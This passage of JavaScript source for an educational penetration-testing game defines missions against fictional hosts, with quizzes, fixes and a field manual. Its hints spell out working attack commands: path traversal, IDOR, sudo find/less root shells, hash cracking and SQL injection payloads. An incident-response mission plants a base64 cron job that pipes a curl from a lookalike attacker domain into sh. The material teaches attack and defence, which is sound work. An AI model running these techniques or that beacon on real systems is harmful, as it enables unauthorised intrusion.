    const base = site({
      '/': page('Postbox Portal', '<h1>Postbox Portal</h1>\n<form method="post" action="/login">\n  <input name="username"> <input name="password" type="password">\n</form>\n<a href="/download?file=terms.txt">Terms</a>'),
      '/login': req => req.method !== 'POST' ? { status: 405, headers: { Allow: 'POST' }, body: 'Method not allowed. Send username and password with POST.\n' } : req.form.username === 'tester' && req.form.password === 'parcel-test' ? (req.emit('login', { svc: 'web', user: 'tester' }), { status: 302, headers: { 'Set-Cookie': 'session=tst-7f3a91c2; Path=/', Location: '/account' }, body: '' }) : { status: 401, headers: {}, body: 'Wrong username or password.\n' },
      '/account': auth(() => page('Account', '<h1>Hello, tester</h1>\n<a href="/api/invoices/1042">Your invoice</a>\n<a href="/download?file=terms.txt">Terms</a>\n<a href="/download?file=rates.txt">Rates</a>')),
      '/download': auth(req => { const p = normPath('/var/www/files/' + (req.query.file || '')), f = h.files[p]; if (!f || f.d) return { status: 404, headers: {}, body: 'No such file: ' + p + '\n' }; if (f.o === 'root' && f.m === '640') return { status: 500, headers: {}, body: 'Permission denied: ' + p + '\n' }; req.emit('lfi', { path: p }); return { status: 200, headers: { 'Content-Type': 'text/plain' }, body: f.c }; })
    });
    h.web = req => { const m = req.path.match(/^\/api\/invoices\/(\d+)$/); if (!m) return base(req);
      return { ...auth(() => { if (!inv[m[1]]) return { status: 404, headers: {}, body: '{"error":"no such invoice"}\n' }; req.emit('invoice', { id: +m[1] }); return { status: 200, headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ id: +m[1], customer: inv[m[1]], address: m[1] === '1042' ? '1 Test Lane' : '17 Ferry Road, flat 2', total: (m[1] * 7 % 190 + .5).toFixed(2) }, null, 2) + '\n' }; })(req) }; };
    return [h]; },
  obj: [
    { t: 'Sign in and collect a session cookie', why: 'The cookie is how the site remembers you. From now on, whoever holds it is you.', on: (e, d) => e === 'login' && d.svc === 'web', h: ['Send the login form. You need to see the response headers.', 'curl -i shows headers. curl -d sends form fields with POST. Look for Set-Cookie.', 'curl -i -d "username=tester&password=parcel-test" http://10.52.8.30/login'] },
    { t: 'Open your own invoice, 1042', why: 'This is the baseline: what the site does when all is well.', on: (e, d) => e === 'invoice' && d.id === 1042, h: ['Send the cookie back with your request.', 'curl -b "name=value" sends a cookie.', 'curl -b "session=tst-7f3a91c2" http://10.52.8.30/api/invoices/1042'] },
    { t: "Open someone else's invoice", why: 'The site checked that you were signed in, but not that the invoice was yours. This is called IDOR, and broken access control has topped the OWASP Top 10.', on: (e, d) => e === 'invoice' && d.id !== 1042, h: ['Invoices are numbered in order.', 'Keep the same cookie and change the number.', 'curl -b "session=tst-7f3a91c2" http://10.52.8.30/api/invoices/1041'] },
    { t: 'Use the download page to read /etc/passwd', why: '../ means "up one folder". Enough of them climbs out of the files folder and into the whole disk. This is path traversal.', on: (e, d) => e === 'lfi' && d.path === '/etc/passwd', h: ['/download?file=terms.txt opens a file from a folder on the server. Can you leave that folder?', 'The files live in /var/www/files. Go up three levels with ../../../', 'curl -b "session=tst-7f3a91c2" "http://10.52.8.30/download?file=../../../etc/passwd"'] }
  ],
  quiz: [
    { q: 'What went wrong with the invoices?', a: ['The server never checks who owns the record', 'The invoice numbers are too short', 'The cookie is not encrypted', 'The API returns JSON'], w: 'Random ids are harder to guess, but the missing piece is the ownership check on every request.' },
    { q: 'What is the right fix for the download page?', a: ['Map a short list of allowed ids to files on the server', 'Remove ../ from the name once', 'Hide the file parameter in a form', 'Return 404 instead of 200'], w: 'Stripping ../ once turns ....// back into ../. Never let user input become a path at all.' },
    { q: 'You could download every invoice. Should you?', a: ['No: one record proves it, and more harms real people', 'Yes: more evidence makes a better report', 'Yes, if you delete them later', 'Only at night'], w: 'Take the least that proves the point. That is in your scope, and in data protection law.' }
  ],
  fix: 'Check ownership on the server for every record, serve files by id from a fixed list, and add tests that try to cross accounts.' },

{ id: 'c6', title: 'Climb', client: 'Foxglove University', place: 'Melbourne', at: [-37.81, 144.96], relay: [1.35, 103.82], pay: 2200, xp: 280, skill: 'Linux privilege escalation',
  brief: `Foxglove's teaching server has 900 student accounts. They want to know whether one bored student could become the administrator.\n\nHere is a student account. See how high it goes.\n\nssh student@10.60.2.7\nPassword: foxglove-lab`,
  scope: { in: ['10.60.2.7  lab.foxglove.example'], out: [], note: 'You may become root. Change nothing once you are.' },
  hosts: () => [linux('foxlab', '10.60.2.7', { dns: 'lab.foxglove.example', users: { student: { pw: 'foxglove-lab' }, drhale: { pw: 'thesis!Before!Lunch' } }, ports: [[22, 'ssh', 'OpenSSH 9.6p1 Ubuntu']],
    sudo: { student: ['/usr/bin/find'] },
    files: { '/home/student/README': F('Lab rules: be kind, no mining.\nIf find cannot search a folder, use sudo find. We set that up for coursework 3.\n', 'student'),
      '/root/proof.txt': F('FOXGLOVE-ROOT-5519\nIf you can read this, please tell Dr Hale.\n', 'root', '600'),
      '/opt/backup/nightly.sh': F('#!/bin/bash\n# runs as root every night\ntar -czf /var/backups/homes.tgz /home\n', 'root', '777'),
      '/etc/crontab': F('# m h dom mon dow user command\n17 *  * * *  root  run-parts /etc/cron.hourly\n30 2  * * *  root  /opt/backup/nightly.sh\n') } })],
  obj: [
    { t: 'Log in as the student', why: 'You are inside, but with almost no power. The next step is always the same: look around.', on: (e, d) => e === 'login' && d.user === 'student', h: ['The brief has all you need.', 'ssh USER@ADDRESS', 'ssh student@10.60.2.7 with password foxglove-lab'] },
    { t: 'Find out what you may run as root', why: 'sudo lets chosen users run chosen commands as root. The list is the first thing to check on any Linux machine.', on: (e, d) => e === 'sudol' && d.user === 'student', h: ['One command borrows the administrator\'s power. Ask it what you are allowed.', 'sudo has a flag that lists your rights: -l', 'sudo -l'] },
    { t: 'Turn that permission into a root shell', why: 'find can run other programs with -exec. Started by sudo, it runs them as root. The site GTFOBins catalogues dozens of tools like this.', on: (e, d) => e === 'root' && d.host === '10.60.2.7', h: ['find is harmless until you remember that it can run commands on what it finds.', 'find has -exec COMMAND \\; and COMMAND can be a shell.', 'sudo find . -exec /bin/sh \\; -quit'] },
    { t: 'The code in /root/proof.txt', why: 'Testers agree on a harmless proof file so nobody has to touch real data.', answer: () => 'FOXGLOVE-ROOT-5519', h: ['Only root can open that folder. You are root now.', 'cat the file, then submit the code on its first line.', 'cat /root/proof.txt then submit FOXGLOVE-ROOT-5519'] },
    { t: 'There is a second way up: the path of a script that root runs and anyone can edit', why: 'Whoever can edit a script that root runs is root by tomorrow morning. Good testers do not stop at the first way in.', answer: () => '/opt/backup/nightly.sh', h: ['Root runs some jobs on a schedule. Where is the schedule kept?', 'Read /etc/crontab, then check the script\'s permissions with ls -l. Or search with find / -type f -perm -o+w', 'cat /etc/crontab then ls -l /opt/backup then submit /opt/backup/nightly.sh'] }
  ],
  quiz: [
    { q: 'Why is "sudo find" dangerous?', a: ['find can launch any program, so it launches a root shell', 'find is slow on large disks', 'find shows hidden files', 'find changes file permissions by default'], w: 'Many everyday tools can start others: vim, less, awk, tar. Granting one is often granting them all.' },
    { q: 'What permission should nightly.sh have?', a: ['Writable by root only (755 or 700)', '777 so backups never fail', '666 so it cannot be run', 'It does not matter, cron ignores permissions'], w: 'The last digit is "everyone else". 7 there means anyone on the machine can rewrite it.' },
    { q: 'What idea covers both fixes?', a: ['Least privilege: give only the power a job needs', 'Defence by obscurity', 'Always patch on Tuesday', 'Separate the backups by date'], w: 'Students needed to search one folder. They were handed the whole machine.' }
  ],
  fix: 'Remove the sudo rule, set nightly.sh to 700 owned by root, and review every sudoers entry against GTFOBins.' },

{ id: 'c7', title: 'Night shift', client: 'Copperline Museum', place: 'Santiago', at: [-33.45, -70.67], relay: [25.76, -80.19], pay: 2600, xp: 320, skill: 'Incident response and log analysis',
  brief: `Swap sides. Somebody got into Copperline's ticket server last night and it was not us. You are the defender now.\n\nThe logs are in /var/log. Work out who, how, and what they left behind.\n\nssh analyst@10.70.3.11\nPassword: night-shift`,
  scope: { in: ['10.70.3.11  tickets.copperline.example'], out: [], note: 'This is evidence. Read it, do not change it.' },
  hosts: () => { const r = rng(77); let a = '', n = 0; const t = (h, m, s) => `Dec 20 ${[h, m, s].map(x => String(x).padStart(2, '0')).join(':')} tickets sshd[${2100 + n++}]:`;
    const us = ['root', 'admin', 'test', 'oracle', 'ticketing', 'guest'];
    for (let i = 0; i < 9; i++) a += `${t(20, i * 6, 11)} Accepted publickey for curator from 10.70.3.40 port ${50000 + i} ssh2\n`;
    a += `${t(21, 14, 3)} Failed password for curator from 10.70.3.40 port 50311 ssh2\n${t(21, 14, 9)} Accepted password for curator from 10.70.3.40 port 50311 ssh2\n`;
    for (let i = 0; i < 140; i++) { const odd = i % 23 === 7, u = us[Math.floor(r() * 6)]; a += `${t(2, 10 + Math.floor(i / 12), i * 5 % 60)} Failed password for ${u === 'ticketing' || u === 'root' ? '' : 'invalid user '}${u} from ${odd ? '192.0.2.18' : '203.0.113.77'} port ${40000 + i} ssh2\n`; }
    a += `${t(2, 22, 41)} Accepted password for ticketing from 203.0.113.77 port 41877 ssh2\nDec 20 02:23:10 tickets sudo: ticketing : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/tee /etc/cron.d/sysupdate\n`;
    for (let i = 0; i < 6; i++) a += `${t(7, i * 9, 2)} Accepted publickey for curator from 10.70.3.40 port ${51000 + i} ssh2\n`;
    const beacon = 'curl -s http://cdn.copper1ine-updates.example/check';
    return [linux('tickets', '10.70.3.11', { dns: 'tickets.copperline.example', users: { analyst: { pw: 'night-shift' }, curator: { pw: 'amber-room-1' }, ticketing: { pw: 'ticketing' } }, ports: [[22, 'ssh', 'OpenSSH 9.6p1 Ubuntu'], [80, 'http', 'nginx 1.24.0']], web: site({ '/': page('Copperline tickets', '<h1>Book a visit</h1>') }),
      files: { '/var/log/auth.log': F(a), '/etc/cron.d/logrotate': F('0 0 * * * root /usr/sbin/logrotate /etc/logrotate.conf\n'), '/etc/cron.d/sysupdate': F(`# system update helper\n*/15 * * * * root echo ${b64e(beacon)} | base64 -d | sh\n`), '/etc/cron.d/tickets-cleanup': F('15 4 * * * ticketing /srv/tickets/cleanup.sh\n'), '/home/analyst/handover.txt': F('Alarm at 02:23: new file under /etc/cron.d. Nobody on shift made it.\nCurator logs in from 10.70.3.40 every evening, that is normal.\n', 'analyst') } })]; },
  obj: [
    { t: 'Which address made the most failed logins?', why: 'One failure is a typo. Over a hundred in ten minutes is a password-guessing attack. That pipeline works on any log.', answer: () => '203.0.113.77', h: ['Failed logins are in /var/log/auth.log. More than one address appears.', 'Pull the failures with grep, keep only the addresses with grep -oE, then sort | uniq -c | sort -rn to rank them.', `grep Failed /var/log/auth.log | grep -oE "[0-9]+\\.[0-9]+\\.[0-9]+\\.[0-9]+" | sort | uniq -c | sort -rn then submit 203.0.113.77`] },
    { t: 'Which account did they get into?', why: 'The password for ticketing was "ticketing". Guessing 140 times was more than enough.', answer: () => 'ticketing', h: ['Guessing stops when it works. What does a success look like in this log?', 'Search for Accepted lines from the attacker\'s address.', 'grep Accepted /var/log/auth.log | grep 203.0.113.77 then submit ticketing'] },
    { t: 'What file did they plant so they could come back? Full path', why: 'This is persistence. Changing the password would not have removed them.', answer: () => '/etc/cron.d/sysupdate', h: ['Look at what happened in the log straight after they got in.', 'The sudo line in auth.log shows the command. Scheduled jobs live in /etc/cron.d.', 'grep sudo /var/log/auth.log then submit /etc/cron.d/sysupdate'] },
    { t: 'Which domain does the planted job call?', why: 'Base64 is a costume, not a lock. The domain has a 1 where the l should be, which is a lookalike. Now the museum can block it and search for other machines that called it.', answer: () => 'cdn.copper1ine-updates.example', h: ['The job hides its real command as a long string of letters.', 'That is base64. echo STRING | base64 -d turns it back. Do not pipe it to sh!', () => `echo ${b64e('curl -s http://cdn.copper1ine-updates.example/check')} | base64 -d then submit cdn.copper1ine-updates.example`] }
  ],
  quiz: [
    { q: 'What should happen first, now that you know?', a: ['Isolate the server and keep a copy of the evidence', 'Delete the cron file and carry on', 'Hack the attacker back', 'Reinstall at once and wipe the disk'], w: 'Contain, preserve, then clean. Wiping first destroys the answers. Hacking back is illegal in most places.' },
    { q: 'What would have stopped the way in?', a: ['SSH keys only, plus blocking after repeated failures', 'A longer log file', 'Renaming auth.log', 'Closing port 80'], w: 'With PasswordAuthentication no, there is no password to guess.' },
    { q: 'Why does the misspelled domain matter?', a: ['It is an indicator the client can block and hunt for', 'It proves which country they are in', 'It means the attack failed', 'It is only a typo'], w: 'Indicators of compromise let defenders check every other machine for the same visitor.' }
  ],
  fix: 'Isolate, image the disk, remove the cron job, rotate every credential, turn off SSH passwords, and block the domain across the network.' },

{ id: 'c8', title: 'The long way in', client: 'Halcyon Freight', place: 'Rotterdam', at: [51.92, 4.48], relay: [64.15, -21.94], pay: 5000, xp: 600, skill: 'Full engagement: chaining and pivoting',
  brief: `The big one. Halcyon believes its warehouse server cannot be reached from outside, and they are nearly right: only their web server can talk to it.\n\nSo start there, and use it as a stepping stone. No password this time, and no list of steps. Everything you need, you have done before.\n\nTheir security team is awake, and they are good. Keep it quiet.`,
  scope: { in: ['10.80.1.10  edge.halcyon.example', '172.16.9.0/24  internal network, once you can reach it'], out: ['10.80.1.1  their internet provider\'s router'], note: 'Goal: root on the warehouse server. Proof file only.' }, alert: 1.5,
  hosts: () => { const key = '-----BEGIN ' + 'OPENSSH PRIVATE KEY-----\nTHIS-IS-A-GAME-KEY-FOR-HALCYON-EDGE-AND-OPENS-NOTHING-REAL\n-----END ' + 'OPENSSH PRIVATE KEY-----\n';
    const back = site({ '/': page('Yard board', '<h1>Yard board</h1>\n<p>Trucks waiting: 7</p>\n<a href="/export/">Data export</a>'), '/export/': listing('/export/', [['accounts.sql', '611'], ['pallets.csv', '9K']]), '/export/pallets.csv': 'bay,pallets\nA1,14\nA2,9\n', '/export/accounts.sql': () => ({ status: 200, headers: { 'Content-Type': 'text/plain' }, body: `-- yard board accounts\nINSERT INTO accounts VALUES (1,'svc_yard','${md5('Forklift2025!')}');\nINSERT INTO accounts VALUES (2,'jansen','${md5('6kd-wharf-HARE-20')}');\n` }) });
    return [
      linux('edge', '10.80.1.10', { dns: 'edge.halcyon.example', nets: ['vpn', 'corp'], alt: '172.16.9.4', users: { deploy: { pw: null } }, keys: { deploy: key },
        ports: [[22, 'ssh', 'OpenSSH 9.6p1 Ubuntu'], [80, 'http', 'nginx 1.24.0', 'http-title: Halcyon Freight'], [18080, 'http', 'nginx 1.24.0', 'http-title: Release files', 'high']],
        web: req => req.port === 80 ? site({ '/': page('Halcyon Freight', '<h1>We move it.</h1>') })(req) : req.port === 18080 ? site({ '/': page('Release files', '<h1>Release files</h1>\n<p>Internal use. Ask Jansen.</p>'), '/tools/': listing('/tools/', [['deploy_key', '411'], ['HOWTO.txt', '96']]), '/tools/HOWTO.txt': 'To push a release: ssh -i deploy_key deploy@edge.halcyon.example\n', '/tools/deploy_key': () => ({ status: 200, headers: { 'Content-Type': 'application/octet-stream' }, body: key }) })(req) : null,
        files: { '/etc/hosts': F('127.0.0.1 localhost\n172.16.9.4 edge\n172.16.9.25 warehouse\n'), '/home/deploy/todo.txt': F('- take the release files off port 18080 (since March...)\n- ask svc_yard owner to stop using the forklift password\n', 'deploy') } }),
      linux('warehouse', '172.16.9.25', { nets: ['corp'], users: { svc_yard: { pw: 'Forklift2025!' }, jansen: { pw: '6kd-wharf-HARE-20' } }, ports: [[22, 'ssh', 'OpenSSH 9.6p1 Ubuntu'], [80, 'http', 'nginx 1.24.0']], web: back,
        sudo: { svc_yard: ['/usr/bin/less /var/log/yard.log'] },
        files: { '/var/log/yard.log': F('06:00 bay A1 open\n06:02 truck HF-204 arrived\n06:31 truck HF-204 left\n', 'root', '640'), '/root/proof.txt': F('HALCYON-ROOT-0098\nYou took the long way in. So would they.\n', 'root', '600') } }),
      linux('isp-router', '10.80.1.1', { oos: 'the internet provider', ports: [[23, 'telnet', 'BusyBox']] })]; },
  obj: [
    { t: 'Find every open port on the edge server', why: 'A plain nmap scan covers the 1,000 most common ports. There are 65,535. Port 18080 was hiding in the rest.', on: (e, d) => e === 'scan' && d.ip === '10.80.1.10' && d.found.includes(18080), h: ['The normal scan does not check every port.', '-p- scans all 65,535. Add -T2 to go gently.', 'nmap -p- -T2 10.80.1.10'] },
    { t: 'Get a login shell on the edge server', why: 'A private key is a password in a file. It was sitting on a forgotten web server.', on: (e, d) => e === 'login' && d.host === '10.80.1.10', h: ['The odd port is a web server. Look for folders that are not linked.', 'gobuster on port 18080, download the key with curl -o, chmod 600 it, then ssh -i KEY.', 'curl -o key http://10.80.1.10:18080/tools/deploy_key then chmod 600 key then ssh -i key deploy@10.80.1.10'] },
    { t: 'From the edge server, find the warehouse server', why: 'This is pivoting. You see the internal network through a machine that is already on it, using only what is installed there.', on: (e, d) => e === 'http' && d.ip === '172.16.9.25', h: ['Which machines does this one know about? There is no nmap here.', 'Read /etc/hosts or run ip neigh. Test a port with nc -zv ADDRESS PORT, then curl it.', 'cat /etc/hosts then curl http://172.16.9.25/'] },
    { t: 'Recover working credentials for the warehouse', why: 'The export was "internal only", so nobody protected it. Inside is not the same as safe.', on: (e, d) => e === 'login' && d.host === '172.16.9.25', h: ['The yard board links to a data export. You know that kind of hash.', 'Copy the svc_yard hash to a file on kestrel, crack it with john --rules, then ssh onward from edge.', 'curl http://172.16.9.25/export/accounts.sql then crack it on kestrel, then from edge: ssh svc_yard@172.16.9.25 with password Forklift2025!'] },
    { t: 'The code in /root/proof.txt on the warehouse server', why: 'less can start a shell with !sh, and sudo ran less as root. That is the whole chain: a forgotten port, a stray key, a weak hash, a loose sudo rule.', answer: () => 'HALCYON-ROOT-0098', h: ['Same first question as at Foxglove.', 'sudo -l shows one allowed command: a pager. Pagers can start other programs.', 'sudo less /var/log/yard.log then at the : prompt type !sh then cat /root/proof.txt'] }
  ],
  quiz: [
    { q: 'What is the most useful way to report this?', a: ['As one attack path, with each link and its fix', 'As a list of commands you ran', 'As one critical bug: less', 'As a score out of ten'], w: 'Each link looks minor alone. The story shows the client why all of them matter, and where to cut first.' },
    { q: 'What would have stopped you moving inward?', a: ['Network segmentation: edge should not reach warehouse freely', 'A longer hostname', 'Moving the web server to port 8443', 'Hiding /etc/hosts'], w: 'Assume the outer server will fall one day. Decide now what it can reach when it does.' },
    { q: 'You have root. What do you do before you finish?', a: ['Remove your key and test files, and list all you touched', 'Leave a back door for the retest', 'Change the root password', 'Patch the server yourself'], w: 'Leave the place as you found it, and tell them everything. Trust is the job.' }
  ],
  fix: 'Take down port 18080, replace the deploy key, firewall edge from warehouse, move to salted slow hashes, and drop the sudo rule for less.' }
];

const UPGRADES = [
  { id: 'cpu', name: 'Faster processor', cost: 700, d: 'Scans and cracking finish in half the time.' },
  { id: 'quiet', name: 'Quiet timing profile', cost: 1200, d: 'Everything you run raises trace risk 40% less.' },
  { id: 'cool', name: 'Second exit address', cost: 1600, d: 'Trace risk fades twice as fast.' },
  { id: 'gpu', name: 'Graphics card', cost: 2400, d: 'Cracking is near instant. bcrypt still does not care.' },
  { id: 'amber', theme: 1, name: 'Amber screen', cost: 1500, d: 'A warm 1980s terminal look.' },
  { id: 'ice', theme: 1, name: 'Ice screen', cost: 3000, d: 'Cold blue on black.' },
  { id: 'rose', theme: 1, name: 'Rose screen', cost: 5000, d: 'For people who have earned it.' }
];
const RANKS = [[0, 'Provisional'], [50, 'Trainee'], [150, 'Junior tester'], [400, 'Tester'], [800, 'Consultant'], [1400, 'Senior consultant'], [2000, 'Principal'], [3500, 'Partner'], [6000, 'Red team lead'], [10000, 'Legend']];

// ---------- field manual ----------
const MANUAL = [
  { t: 'Permission and scope', x: 'c0', b: 'Testing a system without the owner\'s written permission is a crime in most countries: the Computer Fraud and Abuse Act in the US, the Computer Misuse Act in the UK, and similar laws elsewhere. Good intentions are not a defence. A real engagement has a signed scope that names the addresses, the dates and the limits.', d: 'If you find a hole by accident, stop, and look for the owner\'s security.txt or disclosure policy.' },
  { t: 'The order of work', x: 'c0', b: 'Reconnaissance, scanning, gaining access, raising privileges, moving on, reporting. Most of the time goes into the first two. When you are stuck, you have usually not looked hard enough yet.', d: 'Defenders read the same list. Each stage is a chance to notice.' },
  { t: 'Port scanning', x: 'c1', c: ['nmap -sV ADDRESS', 'nmap -p- -T2 ADDRESS', 'nmap -sC -sV -oN out.txt ADDRESS'], b: 'A port is a numbered door. nmap knocks on each and reports which answer. -sV asks what is behind it, -sC runs safe checks, -p- tries all 65,535 and -T sets the speed from 0 (slow, quiet) to 5 (fast, loud).', d: 'Close what you do not use, firewall the rest, and alert on one address touching many ports.' },
  { t: 'Anonymous FTP', x: 'c1', c: ['ftp ADDRESS'], b: 'Some FTP servers accept the name "anonymous" with any password. Always check it when port 21 is open.', d: 'anonymous_enable=NO in vsftpd, or better, replace FTP with SFTP.' },
  { t: 'Finding hidden web content', x: 'c2', c: ['curl http://ADDRESS/robots.txt', 'gobuster dir -u http://ADDRESS -w WORDLIST'], b: 'Pages without links still answer. Check robots.txt, HTML comments and common names. 200 is found, 301 is a folder, 403 is there but refused, 404 is absent.', d: 'Keep backups and .git folders out of the web root. Rate-limit clients that collect hundreds of 404s.' },
  { t: 'Passwords and hashes', x: 'c3', c: ['hashid HASH', 'john --wordlist=LIST --rules FILE', 'john --show FILE'], b: 'Sites should store a hash, not the password. MD5 (32 hex characters) and SHA-256 (64) are fast, so guesses are cheap. bcrypt ($2b$) and Argon2 ($argon2id$) are slow on purpose. Rules bend each word the way people do: Summer2026!', d: 'Slow salted hashes, long passphrases, breach-list screening and a second factor.' },
  { t: 'SQL injection', x: 'c4', c: ["id=1'", 'id=1+ORDER+BY+3', 'id=0+UNION+SELECT+a,b,c+FROM+table'], b: 'When input is glued into a query, it can change the query. Test with a quote, count columns with ORDER BY, then use UNION SELECT to read other tables. The id=0 empties the first result so that yours stands out.', d: 'Parameterized queries, every time. Then a limited database account.' },
  { t: 'Broken access control', x: 'c5', c: ['curl -b "session=VALUE" URL'], b: 'Being signed in is not the same as being allowed. Change ids, change paths, drop the cookie, and see whether the server objects. IDOR means the server trusts the id you send.', d: 'Check ownership on the server for every request. Hiding a button is not a check.' },
  { t: 'Path traversal', x: 'c5', c: ['file=../../../etc/passwd'], b: 'If a page opens a file by a name you supply, ../ may climb out of its folder. /etc/passwd makes a good harmless proof, because every user can read it.', d: 'Never build a path from user input. Map ids to files.' },
  { t: 'Raising privileges on Linux', x: 'c6', c: ['sudo -l', 'find / -perm -4000 2>/dev/null', 'cat /etc/crontab', 'find / -type f -perm -o+w 2>/dev/null'], b: 'Check what sudo allows, which programs carry the SUID bit, what root runs on a schedule, and whether you can write to any of it. Look the programs up on GTFOBins.', d: 'Short sudo lists, no tools that can start a shell, and scripts writable by root alone.' },
  { t: 'Reading logs', x: 'c7', c: ['grep Failed auth.log | grep -oE "[0-9.]+{7,}" | sort | uniq -c | sort -rn'.replace('"[0-9.]+{7,}"', '"([0-9]+\\.){3}[0-9]+"')], b: 'Filter, extract, sort, count, rank. That one pipeline answers most first questions in an investigation: who, how often, and when it worked.', d: 'Send logs to another machine. An intruder with root will edit the local ones.' },
  { t: 'Persistence and encoding', x: 'c7', c: ['ls -la /etc/cron.d', 'echo STRING | base64 -d'], b: 'Intruders leave a way back: scheduled jobs, extra SSH keys, new accounts. Commands are often wrapped in base64 to look like noise. Decode it, never run it.', d: 'Watch those folders for changes, and compare against a known-good image.' },
  { t: 'Pivoting', x: 'c8', c: ['cat /etc/hosts', 'ip neigh', 'nc -zv ADDRESS PORT'], b: 'A machine you hold can see networks that you cannot. Look at its neighbours and use the tools already installed.', d: 'Segment the network, so losing one machine does not mean losing the rest.' }
];
const PRACTICE = [['OverTheWire: Bandit', 'https://overthewire.org/wargames/bandit/', 'Free. A real shell, one puzzle at a time. The best next step after this game.'], ['PortSwigger Web Security Academy', 'https://portswigger.net/web-security', 'Free labs on SQL injection, access control and more.'], ['TryHackMe', 'https://tryhackme.com', 'Guided rooms for beginners, free and paid.'], ['Hack The Box', 'https://www.hackthebox.com', 'Harder machines that you are allowed to attack.'], ['OWASP Juice Shop', 'https://owasp.org/www-project-juice-shop/', 'A deliberately broken shop to run on your own computer.']];
